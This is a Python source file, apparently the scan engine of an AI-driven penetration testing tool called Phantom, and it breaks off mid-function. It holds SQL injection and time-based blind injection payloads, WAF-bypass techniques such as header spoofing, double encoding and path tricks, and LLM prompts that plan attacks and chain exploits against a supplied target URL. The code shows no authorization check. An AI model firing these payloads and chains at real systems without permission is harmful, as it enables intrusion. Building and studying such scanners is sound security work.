"""Scan orchestration engine — runs the full Phantom pipeline.

Orchestrates: recon -> vuln analysis -> exploitation -> reporting
All events stream to Convex in real-time as they happen.
"""

import asyncio
import os
import re
import time
import json
import traceback
import httpx
from datetime import datetime
from urllib.parse import urlparse

from dotenv import load_dotenv
load_dotenv(os.path.join(os.path.dirname(__file__), '..', '.env'))

from recon import black_box_recon, AttackSurface
from convex_client import emit_scan_event, create_scan_record, update_scan_record
from sandbox import daytona_manager
from memory import scan_memory
from alerts import send_critical_alert, send_report
from bedrock_client import call_haiku, call_sonnet
from sandbox_exploit import run_sandbox_exploit
from proof_agent import ProofAgent

SEVERITY_WEIGHTS = {"critical": 20, "high": 10, "medium": 5, "low": 2}


class ScanState:
    """Mutable state shared across parallel analyzers for real-time updates."""
    def __init__(self, scan_id: str, target_url: str):
        self.scan_id = scan_id
        self.target_url = target_url
        self.confirmed_vulns: list = []
        self.risk_score: int = 0
        self.raw_evidence: list = []  # Raw HTTP evidence for report generation
        self._lock = asyncio.Lock()
        # Feature 6: Intel Board — real-time agent dialogue
        self.intel_board: list[dict] = []
        self._intel_lock = asyncio.Lock()

    async def post_intel(self, from_agent: str, intel_type: str, data: dict, scan_id: str):
        """Post intel to the shared board. Types: credentials, internal_endpoint, leaked_data, session_token, tech_detail"""
        async with self._intel_lock:
            entry = {"from": from_agent, "type": intel_type, "data": data, "timestamp": time.time()}
            self.intel_board.append(entry)
            await emit_scan_event(scan_id, "intel_shared", entry, time.time() * 1000)

    def get_intel(self, intel_type: str | None = None) -> list[dict]:
        """Read intel from the board, optionally filtered by type."""
        if intel_type:
            return [i for i in self.intel_board if i["type"] == intel_type]
        return list(self.intel_board)

    async def add_vuln(self, vuln: dict, email: str | None = None):
        """Add a confirmed vuln and emit events immediately."""
        async with self._lock:
            self.confirmed_vulns.append(vuln)
            severity = vuln.get("severity", "medium")
            self.risk_score = min(100, self.risk_score + SEVERITY_WEIGHTS.get(severity, 2))

            await emit_scan_event(self.scan_id, "vuln_confirmed", vuln, time.time() * 1000)
            await emit_scan_event(self.scan_id, "risk_score_update", {
                "score": self.risk_score
            }, time.time() * 1000)

            # Replay confirmed exploit against real target
            if vuln.get("category") in ("Injection", "XSS", "Auth", "SSRF", "IDOR"):
                asyncio.create_task(run_sandbox_exploit(self.scan_id, vuln, self.target_url))

            # Send AgentMail alert for critical/high
            if severity in ("critical", "high") and email:
                try:
                    await send_critical_alert(vuln, email)
                except Exception as e:
                    print(f"[alert-error] {e}")


async def _emit_agent_message(scan_id: str, from_agent: str, to_agent: str, message: str, message_type: str):
    """Emit an inter-agent communication event for the frontend arena."""
    await emit_scan_event(scan_id, "agent_message", {
        "from": from_agent,
        "to": to_agent,
        "message": message,
        "messageType": message_type,
    }, time.time() * 1000)


async def _claude_analyze(scan_id: str, category: str, test_results: list, state: ScanState, email: str):
    """Use Claude to intelligently analyze HTTP test results for vulnerabilities."""
    if not test_results:
        return

    # Store raw evidence for report generation
    async with state._lock:
        state.raw_evidence.append({
            "category": category,
            "test_count": len(test_results),
            "results": test_results[:20],  # Keep top 20 per category
        })

    results_str = json.dumps(test_results[:30], indent=2, default=str)[:12000]

    system = """You are a security vulnerability analyzer for a black-box penetration test.
Analyze the HTTP test results below. Look for:
- SQL error messages, stack traces, or database error leakage
- Reflected input in HTML that could enable XSS
- Status code anomalies (200 on auth bypass, 500 on injection)
- Response size/timing differences that suggest blind injection
- Sensitive data exposure (emails, tokens, internal paths)
- Missing security controls (no rate limiting, weak auth)
- SSRF indicators (internal IP data, cloud metadata)
- IDOR (accessing other users' data with sequential IDs)

Return ONLY a JSON array of confirmed vulnerabilities. Each object must have:
- vulnType: string (e.g. "SQL Injection", "Reflected XSS", "IDOR")
- severity: "critical" | "high" | "medium" | "low"
- endpoint: string (the path tested)
- method: "GET" | "POST"
- payload: string (what was sent)
- proof: string (why you believe this is a real vulnerability — cite specific response data)
- cwe: string (e.g. "CWE-89")

If no vulnerabilities are confirmed, return [].
Be conservative — only report real findings with clear evidence. Do not guess."""

    prompt = f"Analyze these {category} test results from a black-box pentest:\n\n{results_str}"

    try:
        await emit_scan_event(scan_id, "claude_reasoning", {
            "analyzer": category,
            "phase": "analyzing",
            "message": f"Claude analyzing {len(test_results)} {category} test results...",
        }, time.time() * 1000)

        raw = await asyncio.to_thread(call_haiku, prompt, system)

        # Stream the reasoning before the JSON
        reasoning_text = raw.split("[")[0].strip() if "[" in raw else ""
        if reasoning_text and len(reasoning_text) > 20:
            await emit_scan_event(scan_id, "claude_reasoning", {
                "analyzer": category,
                "phase": "reasoning",
                "message": reasoning_text[:500],
            }, time.time() * 1000)

        # Extract JSON array from response
        match = re.search(r'\[.*\]', raw, re.DOTALL)
        if not match:
            await emit_scan_event(scan_id, "claude_reasoning", {
                "analyzer": category,
                "phase": "complete",
                "message": f"No vulnerabilities confirmed in {category} analysis.",
            }, time.time() * 1000)
            return
        vulns = json.loads(match.group())
        if not isinstance(vulns, list):
            return

        await emit_scan_event(scan_id, "claude_reasoning", {
            "analyzer": category,
            "phase": "complete",
            "message": f"Claude confirmed {len(vulns)} {category} finding(s)." if vulns else f"No {category} vulnerabilities confirmed.",
            "findingCount": len(vulns),
        }, time.time() * 1000)

        for v in vulns:
            if not isinstance(v, dict):
                continue
            if not v.get("vulnType") or not v.get("endpoint"):
                continue
            await state.add_vuln({
                "vulnType": v.get("vulnType", category),
                "category": category,
                "severity": v.get("severity", "medium"),
                "endpoint": v.get("endpoint", ""),
                "method": v.get("method", "GET"),
                "payload": v.get("payload", ""),
                "proof": v.get("proof", "AI-detected vulnerability"),
                "cwe": v.get("cwe", ""),
            }, email)

            await _emit_agent_message(scan_id, f"{category} Analyzer", "Report Agent",
                f"Confirmed {v.get('severity', 'medium').upper()} {v.get('vulnType', category)} at {v.get('endpoint', '?')}",
                "alert")

    except Exception as e:
        print(f"[claude-analyze-{category}] Error: {e}")
        traceback.print_exc()


async def _verify_findings(scan_id: str, state: ScanState, target_url: str):
    """Feature 5: Finding Verification — second agent reproduces each vuln with a variant payload."""
    vulns = state.confirmed_vulns
    if not vulns:
        return

    await emit_scan_event(scan_id, "verification_started", {
        "total": len(vulns),
    }, time.time() * 1000)

    sem = asyncio.Semaphore(5)

    async def verify_one(idx: int, vuln: dict):
        async with sem:
            try:
                vuln_type = vuln.get("vulnType", "")
                endpoint = vuln.get("endpoint", "")
                original_payload = vuln.get("payload", "")
                method = vuln.get("method", "GET")

                # Ask Claude for a variant payload
                system = "You are a security testing assistant. Generate ONE variant payload to verify a vulnerability. Return ONLY JSON: {\"variant_payload\": \"...\"}"
                prompt = f"Generate a variant payload for {vuln_type} at {endpoint}. Original payload: {original_payload}"

                raw = await asyncio.to_thread(call_haiku, prompt, system)
                match = re.search(r'\{.*\}', raw, re.DOTALL)
                if not match:
                    vuln["verification"] = "unverified"
                    return

                variant_data = json.loads(match.group())
                variant_payload = variant_data.get("variant_payload", "")
                if not variant_payload:
                    vuln["verification"] = "unverified"
                    return

                # Test the variant
                full_url = endpoint if endpoint.startswith("http") else f"{target_url.rstrip('/')}{endpoint}"
                async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                             headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:
                    if method.upper() == "POST":
                        resp = await client.post(full_url, data={"payload": variant_payload}, timeout=10)
                    else:
                        resp = await client.get(full_url, params={"q": variant_payload}, timeout=10)

                    # Simple check: non-error response with interesting indicators
                    variant_succeeded = False
                    body = resp.text.lower()
                    if vuln.get("cwe") == "CWE-89" and any(ind in body for ind in ["sql", "error", "syntax"]):
                        variant_succeeded = True
                    elif vuln.get("cwe") == "CWE-79" and variant_payload.lower() in body:
                        variant_succeeded = True
                    elif resp.status_code == 200 and vuln.get("cwe") in ("CWE-639", "CWE-918"):
                        variant_succeeded = True

                    confidence = "double-verified" if variant_succeeded else "single-verified"
                    vuln["verification"] = confidence

                    await emit_scan_event(scan_id, "verification_result", {
                        "vuln_index": idx,
                        "original_payload": str(original_payload)[:100],
                        "variant_payload": str(variant_payload)[:100],
                        "variant_succeeded": variant_succeeded,
                        "confidence": confidence,
                    }, time.time() * 1000)

            except Exception as e:
                print(f"[verify-error] vuln {idx}: {e}")
                vuln["verification"] = "unverified"

    tasks = [verify_one(i, v) for i, v in enumerate(vulns[:10])]
    await asyncio.gather(*tasks, return_exceptions=True)

    verified = sum(1 for v in vulns if v.get("verification") == "double-verified")
    await emit_scan_event(scan_id, "agent_thought", {
        "thought": f"Verification complete: {verified}/{len(vulns[:10])} double-verified"
    }, time.time() * 1000)


async def _attempt_exploit_chains(scan_id: str, state: ScanState, target_url: str):
    """Feature 2: Multi-step Exploit Chains — chain confirmed vulns together."""
    vulns = state.confirmed_vulns
    if len(vulns) < 2:
        return

    try:
        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"Analyzing {len(vulns)} vulns for exploit chain opportunities..."
        }, time.time() * 1000)

        vulns_summary = json.dumps([{
            "index": i, "type": v.get("vulnType"), "endpoint": v.get("endpoint"),
            "method": v.get("method"), "severity": v.get("severity"), "payload": str(v.get("payload", ""))[:100]
        } for i, v in enumerate(vulns)], default=str)[:8000]

        system = """You are an exploit chain specialist. Given confirmed vulnerabilities, identify chains where one vuln enables another (e.g., auth bypass → IDOR, SSRF → data exfil).

Return ONLY a JSON array (or [] if no chains possible):
[{"chain_name": "name", "steps": [{"vuln_index": 0, "action": "what to do", "expected_output": "what we get", "uses_output_from": null}], "impact": "what the chain achieves"}]

Only propose chains that are logically sound. Max 3 chains."""

        prompt = f"Find exploit chains in these vulns:\n{vulns_summary}"
        raw = await asyncio.to_thread(call_haiku, prompt, system)

        match = re.search(r'\[.*\]', raw, re.DOTALL)
        if not match:
            return

        chains = json.loads(match.group())
        if not isinstance(chains, list) or not chains:
            return

        for chain in chains[:3]:
            chain_name = chain.get("chain_name", "Unknown Chain")
            steps = chain.get("steps", [])
            impact = chain.get("impact", "")

            await emit_scan_event(scan_id, "chain_started", {
                "chain_name": chain_name, "step_count": len(steps), "impact": impact,
            }, time.time() * 1000)

            chain_succeeded = True
            for step_idx, step in enumerate(steps):
                vuln_idx = step.get("vuln_index", 0)
                action = step.get("action", "")

                await emit_scan_event(scan_id, "chain_step", {
                    "chain_name": chain_name, "step_index": step_idx,
                    "vuln_index": vuln_idx, "action": action,
                    "status": "executing",
                }, time.time() * 1000)

                # Execute the step against the real target
                try:
                    if vuln_idx < len(vulns):
                        vuln = vulns[vuln_idx]
                        endpoint = vuln.get("endpoint", "")
                        full_url = endpoint if endpoint.startswith("http") else f"{target_url.rstrip('/')}{endpoint}"
                        method = vuln.get("method", "GET")
                        payload = vuln.get("payload", "")

                        async with httpx.AsyncClient(follow_redirects=True, timeout=12) as client:
                            if method.upper() == "POST":
                                resp = await client.post(full_url, data={"payload": payload}, timeout=10)
                            else:
                                resp = await client.get(full_url, params={"q": payload}, timeout=10)

                            step_success = resp.status_code in (200, 201, 301, 302)
                            await emit_scan_event(scan_id, "chain_step", {
                                "chain_name": chain_name, "step_index": step_idx,
                                "vuln_index": vuln_idx, "action": action,
                                "status": "success" if step_success else "failed",
                                "http_status": resp.status_code,
                            }, time.time() * 1000)

                            if not step_success:
                                chain_succeeded = False
                                break
                except Exception as e:
                    chain_succeeded = False
                    await emit_scan_event(scan_id, "chain_step", {
                        "chain_name": chain_name, "step_index": step_idx,
                        "status": "failed", "error": str(e)[:100],
                    }, time.time() * 1000)
                    break

            await emit_scan_event(scan_id, "chain_complete", {
                "chain_name": chain_name, "success": chain_succeeded, "impact": impact,
            }, time.time() * 1000)

            if chain_succeeded:
                await state.add_vuln({
                    "vulnType": f"Exploit Chain: {chain_name}",
                    "severity": "critical",
                    "endpoint": "Multiple endpoints",
                    "method": "CHAIN",
                    "payload": f"{len(steps)}-step chain",
                    "proof": f"Chain succeeded: {impact}",
                    "cwe": "CWE-284",
                })

    except Exception as e:
        print(f"[chain-error] {e}")
        traceback.print_exc()


async def _plan_attack_strategy(scan_id: str, attack_surface: AttackSurface, state: ScanState):
    """Feature 1: Adaptive Attack Planner — Claude decides which analyzers to run and in what priority."""
    all_analyzers = [
        ("Injection", _analyze_injection),
        ("XSS", _analyze_xss),
        ("Auth", _analyze_auth),
        ("SSRF", _analyze_ssrf),
        ("IDOR", _analyze_idor),
        ("Architecture", _analyze_architecture),
    ]

    try:
        # Summarize attack surface for Claude
        summary = {
            "endpoint_count": len(attack_surface.endpoints),
            "form_count": len(attack_surface.forms),
            "auth_flow_count": len(attack_surface.auth_flows),
            "api_route_count": len(attack_surface.api_routes),
            "tech_stack": attack_surface.tech_stack,
            "has_url_params": any(
                any(p.lower() in ("url", "link", "redirect", "callback", "src", "href")
                    for p in ep.get("params", []))
                for ep in attack_surface.endpoints
            ),
            "has_sequential_ids": any(re.search(r'/\d+', ep.get("path", "")) for ep in attack_surface.endpoints),
            "param_names": list(set(
                p for ep in attack_surface.endpoints for p in ep.get("params", [])
            ))[:20],
            "sample_paths": [ep.get("path", "/") for ep in attack_surface.endpoints[:15]],
        }

        system = """You are an attack strategist for a black-box pentest. Given the attack surface summary, decide which analyzers to run and in what priority order. Available analyzers: Injection, XSS, Auth, SSRF, IDOR, Architecture.

Return ONLY a JSON object:
{"analyzers": [{"name": "AnalyzerName", "priority": 1, "reasoning": "why"}], "skipped": [{"name": "AnalyzerName", "reason": "why skip"}]}

Rules:
- Always include Architecture (it's cheap, uses AI reasoning only)
- Skip SSRF if no URL-accepting params and no proxy/redirect/callback paths
- Skip Auth if no auth flows found
- Skip IDOR if no sequential ID patterns in paths
- Prioritize analyzers most likely to find vulns given the surface"""

        prompt = f"Plan attack strategy for this surface:\n{json.dumps(summary, default=str)}"

        raw = await asyncio.to_thread(call_haiku, prompt, system)
        match = re.search(r'\{.*\}', raw, re.DOTALL)
        if not match:
            raise ValueError("No JSON in response")

        plan = json.loads(match.group())
        planned = plan.get("analyzers", [])
        skipped = plan.get("skipped", [])

        # Emit strategy events
        await emit_scan_event(scan_id, "strategy_planned", {
            "analyzers": planned, "skipped": skipped,
        }, time.time() * 1000)

        for item in planned:
            await emit_scan_event(scan_id, "strategy_reasoning", {
                "analyzer": item.get("name"), "priority": item.get("priority"),
                "reasoning": item.get("reasoning", ""),
            }, time.time() * 1000)

        # Build filtered list sorted by priority
        planned_names = {a["name"] for a in planned}
        name_to_fn = {name: fn for name, fn in all_analyzers}
        result = []
        for item in sorted(planned, key=lambda x: x.get("priority", 99)):
            name = item["name"]
            if name in name_to_fn:
                result.append((name, name_to_fn[name]))

        # Ensure we don't lose analyzers that weren't mentioned
        for name, fn in all_analyzers:
            if name not in planned_names and name not in {s["name"] for s in skipped}:
                result.append((name, fn))

        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"Strategy planned: running {len(result)} analyzers, skipped {len(skipped)}"
        }, time.time() * 1000)

        return result

    except Exception as e:
        print(f"[planner-error] {e}, falling back to all analyzers")
        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"Strategy planner failed ({str(e)[:50]}), running all analyzers"
        }, time.time() * 1000)
        return all_analyzers


async def run_scan(scan_id: str, target_url: str, email: str):
    """Execute the full Phantom scan pipeline."""
    start_time = time.time()
    state = ScanState(scan_id, target_url)

    try:
        await create_scan_record(scan_id, target_url)

        await emit_scan_event(scan_id, "agent_thought", {
            "thought": "Initializing Phantom scan environment..."
        }, time.time() * 1000)

        # Phase 0: Sandbox
        sandbox = await daytona_manager.create_scan_sandbox(scan_id)

        # Phase 1: Memory
        memory_context = await scan_memory.load_target_context(target_url)
        if memory_context.confirmed_vulns:
            await emit_scan_event(scan_id, "agent_thought", {
                "thought": f"Loaded {len(memory_context.confirmed_vulns)} findings from previous scans"
            }, time.time() * 1000)

        # Phase 2: Reconnaissance
        attack_surface = await black_box_recon(target_url, scan_id, memory_context)

        # Emit recon summary with full attack surface stats
        await emit_scan_event(scan_id, "recon_summary", {
            "endpoints": len(attack_surface.endpoints),
            "forms": len(attack_surface.forms),
            "authFlows": len(attack_surface.auth_flows),
            "apiRoutes": len(attack_surface.api_routes),
            "subdomains": len(attack_surface.subdomains),
            "techStack": attack_surface.tech_stack,
            "cookies": len(attack_surface.cookies),
            "securityHeaders": {
                path: {
                    "hsts": "strict-transport-security" in {k.lower(): v for k, v in hdrs.items()},
                    "csp": "content-security-policy" in {k.lower(): v for k, v in hdrs.items()},
                    "xfo": "x-frame-options" in {k.lower(): v for k, v in hdrs.items()},
                    "xcto": "x-content-type-options" in {k.lower(): v for k, v in hdrs.items()},
                    "cors": "access-control-allow-origin" in {k.lower(): v for k, v in hdrs.items()},
                }
                for path, hdrs in list(attack_surface.endpoint_headers.items())[:20]
            },
        }, time.time() * 1000)

        if not attack_surface.endpoints:
            await emit_scan_event(scan_id, "agent_thought", {
                "thought": "No endpoints discovered. Scan cannot continue."
            }, time.time() * 1000)
            await update_scan_record(scan_id, status="complete", riskScore=0, vulnCount=0)
            await emit_scan_event(scan_id, "scan_complete", {
                "vulnCount": 0, "riskScore": 0,
                "duration": time.time() - start_time,
                "endpointsDiscovered": 0,
            }, time.time() * 1000)
            return {"scanId": scan_id, "status": "complete", "vulnCount": 0, "riskScore": 0}

        # Phase 2.5: Adaptive Attack Planner — Claude decides what to run
        analyzers = await _plan_attack_strategy(scan_id, attack_surface, state)

        # Phase 3: Parallel vulnerability analysis — each analyzer streams its own events
        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"Launching {len(analyzers)} vulnerability analyzers against {len(attack_surface.endpoints)} endpoints..."
        }, time.time() * 1000)

        # Recon handoff messages to all analyzers
        ep_count = len(attack_surface.endpoints)
        form_count = len(attack_surface.forms)
        analyzer_names = [f"{name} Analyzer" for name, _ in analyzers]
        for aname in analyzer_names:
            await _emit_agent_message(scan_id, "Recon", aname,
                f"Found {ep_count} endpoints, {form_count} forms. Starting analysis.",
                "handoff")

        tasks = []
        for name, fn in analyzers:
            tasks.append(_run_analyzer(name, fn, attack_surface, state, scan_id, target_url, email))

        await asyncio.gather(*tasks, return_exceptions=True)

        # Also check security headers (deep analysis)
        await _check_security_headers_deep(attack_surface, state, scan_id, target_url, email)

        # Phase 3.25: Finding Verification — second agent reproduces each vuln
        if state.confirmed_vulns:
            await emit_scan_event(scan_id, "agent_thought", {
                "thought": f"Verifying {len(state.confirmed_vulns)} findings with variant payloads..."
            }, time.time() * 1000)
            try:
                await _verify_findings(scan_id, state, target_url)
            except Exception as e:
                print(f"[verify-phase-error] {e}")
                traceback.print_exc()

        # Phase 3.5: Exploit Chains — chain confirmed vulns together
        if len(state.confirmed_vulns) >= 2:
            await emit_scan_event(scan_id, "agent_thought", {
                "thought": "Attempting multi-step exploit chains..."
            }, time.time() * 1000)
            try:
                await _attempt_exploit_chains(scan_id, state, target_url)
            except Exception as e:
                print(f"[chain-phase-error] {e}")
                traceback.print_exc()

        # Phase 3.75: Visual Proof Generation
        if state.confirmed_vulns:
            await emit_scan_event(scan_id, "agent_thought", {
                "thought": f"Generating visual exploit proofs for {len(state.confirmed_vulns)} vulnerabilities..."
            }, time.time() * 1000)
            try:
                proof_agent = ProofAgent(scan_id, target_url)
                enriched_vulns = await proof_agent.generate_proofs(
                    [dict(v) for v in state.confirmed_vulns]
                )
                state.confirmed_vulns = enriched_vulns
            except Exception as e:
                print(f"[proof-phase-error] {e}")
                traceback.print_exc()

        # Phase 4: Report
        for name in analyzer_names:
            await _emit_agent_message(scan_id, "Report Agent", name,
                "Compiling final report from all findings.", "request")
        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"Generating report. {len(state.confirmed_vulns)} vulnerabilities confirmed."
        }, time.time() * 1000)

        report = await _generate_report(target_url, attack_surface, state, start_time)

        if email:
            try:
                await send_report(report, target_url, email)
            except Exception as e:
                print(f"[report-email-error] {e}")

        # Save to Supermemory
        clean_endpoints = [
            ep.get("path", "") for ep in attack_surface.endpoints
            if ep.get("path", "") not in [v.get("endpoint") for v in state.confirmed_vulns]
        ]
        await scan_memory.save_scan_findings(target_url, {
            "scan_id": scan_id,
            "date": datetime.utcnow().isoformat(),
            "vulns": state.confirmed_vulns,
            "clean": clean_endpoints,
            "endpoints": [ep.get("path", "") for ep in attack_surface.endpoints],
        })

        # Finalize
        await update_scan_record(scan_id, status="complete",
                                  riskScore=state.risk_score,
                                  vulnCount=len(state.confirmed_vulns))

        await emit_scan_event(scan_id, "scan_complete", {
            "vulnCount": len(state.confirmed_vulns),
            "riskScore": state.risk_score,
            "duration": time.time() - start_time,
            "endpointsDiscovered": len(attack_surface.endpoints),
        }, time.time() * 1000)

        await daytona_manager.destroy_sandbox(sandbox.id)

        return {
            "scanId": scan_id,
            "status": "complete",
            "vulnCount": len(state.confirmed_vulns),
            "riskScore": state.risk_score,
            "report": report,
            "findings": [dict(v) for v in state.confirmed_vulns],
        }

    except Exception as e:
        print(f"[scan-error] Scan {scan_id} failed: {e}")
        traceback.print_exc()
        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"Scan error: {str(e)}"
        }, time.time() * 1000)
        await update_scan_record(scan_id, status="failed")
        raise


async def _run_analyzer(name: str, fn, attack_surface, state, scan_id, target_url, email):
    """Wrapper that logs analyzer start/end and catches errors."""
    agent_name = f"{name} Analyzer"
    start_ts = time.time()

    # Calculate test count estimate based on analyzer type
    ep_count = len(attack_surface.endpoints)
    form_count = len(attack_surface.forms)
    test_estimates = {
        "Injection": form_count * 4 + len(attack_surface.api_routes) * 2 + form_count * 2,
        "XSS": ep_count * 4 + form_count * 2 + 10,
        "Auth": len(attack_surface.auth_flows) * 8 + len(attack_surface.auth_flows),
        "SSRF": ep_count * 12,
        "IDOR": ep_count * 4 + len(attack_surface.api_routes) * 2,
        "Architecture": 1,
    }
    est_tests = max(test_estimates.get(name, ep_count), 1)

    await emit_scan_event(scan_id, "analyzer_started", {
        "analyzer": name,
        "estimatedTests": est_tests,
        "endpointCount": ep_count,
    }, time.time() * 1000)
    await emit_scan_event(scan_id, "agent_thought", {
        "thought": f"[{name}] Analysis started — testing {est_tests} attack vectors"
    }, time.time() * 1000)
    await _emit_agent_message(scan_id, agent_name, "Recon",
        f"Received attack surface. Beginning {name.lower()} analysis.", "request")

    vulns_before = len(state.confirmed_vulns)
    try:
        await fn(attack_surface, state, scan_id, target_url, email)
        vulns_found = len(state.confirmed_vulns) - vulns_before
        duration = round(time.time() - start_ts, 1)

        await emit_scan_event(scan_id, "analyzer_complete", {
            "analyzer": name,
            "vulnsFound": vulns_found,
            "duration": duration,
        }, time.time() * 1000)
        await _emit_agent_message(scan_id, agent_name, "Report Agent",
            f"{name} analysis complete. Found {vulns_found} issues in {duration}s.", "finding")
        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"[{name}] Analysis complete — {vulns_found} findings in {duration}s"
        }, time.time() * 1000)
    except Exception as e:
        print(f"[{name}-error] {e}")
        traceback.print_exc()
        duration = round(time.time() - start_ts, 1)
        await emit_scan_event(scan_id, "analyzer_complete", {
            "analyzer": name,
            "vulnsFound": 0,
            "duration": duration,
            "error": str(e)[:100],
        }, time.time() * 1000)
        await emit_scan_event(scan_id, "agent_thought", {
            "thought": f"[{name}] Analysis error: {str(e)[:100]}"
        }, time.time() * 1000)


async def _waf_bypass(scan_id: str, client: httpx.AsyncClient, endpoint: str, full_url: str,
                      method: str, original_payload: str, category: str, state: ScanState):
    """Feature 3: WAF Bypass — try bypass techniques when a 403 is returned."""
    await emit_scan_event(scan_id, "waf_detected", {
        "endpoint": endpoint, "method": method, "category": category,
    }, time.time() * 1000)

    from urllib.parse import quote

    techniques = [
        # Header rotation
        ("header_xff", {"X-Forwarded-For": "127.0.0.1", "X-Originating-IP": "127.0.0.1"}, original_payload, method),
        ("header_xorigurl", {"X-Original-URL": endpoint, "X-Rewrite-URL": endpoint}, original_payload, method),
        # Encoding bypass
        ("url_encode", {}, quote(original_payload), method),
        ("double_encode", {}, quote(quote(original_payload)), method),
        # Method switch
        ("method_switch", {}, original_payload, "PUT" if method == "POST" else "POST"),
        # Path manipulation
        ("path_double_slash", {}, original_payload, method),  # will modify URL
        ("path_dot_segment", {}, original_payload, method),   # will modify URL
    ]

    for technique_name, extra_headers, payload, req_method in techniques:
        try:
            headers = {"User-Agent": "Mozilla/5.0 Phantom/1.0"}
            headers.update(extra_headers)

            target = full_url
            if technique_name == "path_double_slash":
                target = full_url.replace("://", "://PLACEHOLDER", 1).replace("/", "//", 1).replace("://PLACEHOLDER", "://", 1)
            elif technique_name == "path_dot_segment":
                target = full_url + "/..;/" + endpoint.lstrip("/")

            if req_method.upper() in ("POST", "PUT", "PATCH"):
                resp = await client.request(req_method, target, data={"payload": payload}, headers=headers, timeout=10)
            else:
                resp = await client.request(req_method, target, params={"q": payload}, headers=headers, timeout=10)

            success = resp.status_code != 403
            await emit_scan_event(scan_id, "waf_bypass_attempt", {
                "technique": technique_name, "status": resp.status_code, "success": success,
                "endpoint": endpoint, "category": category,
            }, time.time() * 1000)

            if success:
                return resp
        except Exception:
            continue

    return None


async def _emit_attempt(scan_id: str, endpoint: str, method: str, vuln_type: str, payload: str):
    """Emit an exploit attempt event."""
    await emit_scan_event(scan_id, "exploit_attempt", {
        "endpoint": endpoint,
        "method": method,
        "vulnType": vuln_type,
        "payload": str(payload)[:200],
    }, time.time() * 1000)


async def _emit_http_request(scan_id: str, method: str, endpoint: str, status: int, duration_ms: float, analyzer: str, anomaly: str = ""):
    """Emit an HTTP request event for the network waterfall."""
    await emit_scan_event(scan_id, "http_request", {
        "method": method,
        "endpoint": endpoint,
        "status": status,
        "durationMs": round(duration_ms),
        "analyzer": analyzer,
        "anomaly": anomaly,
    }, time.time() * 1000)


async def _analyze_injection(attack_surface: AttackSurface, state: ScanState, scan_id: str, target_url: str, email: str):
    """Test for SQL injection and command injection on POST endpoints and forms."""
    # Intel Board: check for credentials from other agents
    cred_intel = state.get_intel("credentials")
    if cred_intel:
        await emit_scan_event(scan_id, "intel_consumed", {
            "consumer": "Injection", "intel_type": "credentials", "count": len(cred_intel)
        }, time.time() * 1000)

    payloads = [
        ("' OR '1'='1", "SQL Injection"),
        ("' OR 1=1--", "SQL Injection"),
        ("1' AND '1'='1", "SQL Injection"),
        ("'; WAITFOR DELAY '0:0:3'--", "Blind SQL Injection"),
    ]

    sql_indicators = [
        "sql syntax", "mysql", "sqlite", "postgresql", "mariadb",
        "ora-", "unclosed quotation", "unexpected end", "syntax error",
        "sql error", "database error", "sequelize", "prisma",
        "typeorm", "sqlstate", "pg_", "relation \"",
    ]

    test_results = []  # Collect for Claude analysis
    tests_run = 0

    async with httpx.AsyncClient(follow_redirects=True, timeout=12,
                                  headers={"User-Agent": "Mozilla/5.0 Phantom/1.0"}) as client:

        # Test forms with POST actions
        for form in attack_surface.forms:
            action = form.get("action", "")
            if not action:
                continue
            fields = form.get("fields", [])
            if not fields:
                continue

            full_url = action if action.startswith("http") else f"{target_url.rstrip('/')}{action}"

            for payload, vuln_type in payloads:
                await _emit_attempt(scan_id, action, "POST", vuln_type, payload)

                # Build form data with payload in all fields
                form_data = {}
                for f in fields:
                    fname = f.get("name", "") if isinstance(f, dict) else str(f)
                    form_data[fname] = payload

                try:
                    t_start = time.time()
                    resp = await client.post(full_url, data=form_data, timeout=10)
                    t_dur = (time.time() - t_start) * 1000
                    # WAF Bypass: retry on 403
                    if resp.status_code == 403:
                        bypass_resp = await _waf_bypass(scan_id, client, action, full_url, "POST", payload, "Injection", state)
                        if bypass_resp:
                            resp = bypass_resp
                            t_dur = 0
                    body = resp.text.lower()

                    anomaly = ""
                    if any(ind in body for ind in sql_indicators):
                        anomaly = "SQL error in response"
                    elif resp.status_code >= 500:
                        anomaly = f"Server error {resp.status_code}"
                    tests_run += 1
                    # Only emit http_request for anomalies or every 8th request
                    if anomaly or tests_run % 8 == 1:
                        await _emit_http_request(scan_id, "POST", action, resp.status_code, t_dur, "Injection", anomaly)
                    if tests_run % 5 == 0:
                        await emit_scan_event(scan_id, "analyzer_progress", {
                            "analyzer": "Injection",
                            "testsRun": tests_run,
                            "vulnsFound": len(state.confirmed_vulns),
                        }, time.time() * 1000)

                    test_results.append({
                        "endpoint": action, "method": "POST", "payload": payload,
                        "status": resp.status_code, "body_snippet": body[:500],
                        "content_type": resp.headers.get("content-type", ""),
                    })

                    if any(ind in body for ind in sql_indicators):
                        await state.add_vuln({
                            "vulnType": vuln_type,
                            "severity": "critical",
                            "endpoint": action,
                            "method": "POST",
                            "payload": payload,
                            "proof": f"HTTP {resp.status_code} — SQL error indicator in response body",
                            "cwe": "CWE-89",
                        }, email)
                        break

                    # Also try as JSON
                    try:
                        resp2 = await client.post(full_url, json=form_data, timeout=10)
                        body2 = resp2.text.lower()

                        test_results.append({
                            "endpoint": action, "method": "POST (JSON)", "payload": payload,
                            "status": resp2.status_code, "body_snippet": body2[:500],
                            "content_type": resp2.headers.get("content-type", ""),
                        })

                        if any(ind in body2 for ind in sql_indicators):
                            await state.add_vuln({
                                "vulnType": vuln_type,
                                "severity": "critical",
                                "endpoint": action,
                                "method": "POST",
                                "payload": payload,
                                "proof": f"HTTP {resp2.status_code} — SQL error indicator in JSON response",
                                "cwe": "CWE-89",
                            }, email)
                            break
                    except Exception:
                        pass

                except Exception:
                    continue

        # Response differential analysis — timing + size
        timing_payloads = [
            ("1' AND SLEEP(3)--", "Time-based Blind SQL Injection"),
            ("1'; WAITFOR DELAY '0:0:3'--", "Time-based Blind SQL Injection"),
        ]

        for form in attack_surface.forms[:5]:  # Limit to 5 forms for timing tests
            action = form.get("action", "")
            fields = form.get("fields", [])
            if not action or not fields:
                continue

            full_url = action if action.startswith("http") else f"{target_url.rstrip('/')}{action}"

            # Baseline request with normal values
            baseline_data = {}
            for f in fields:
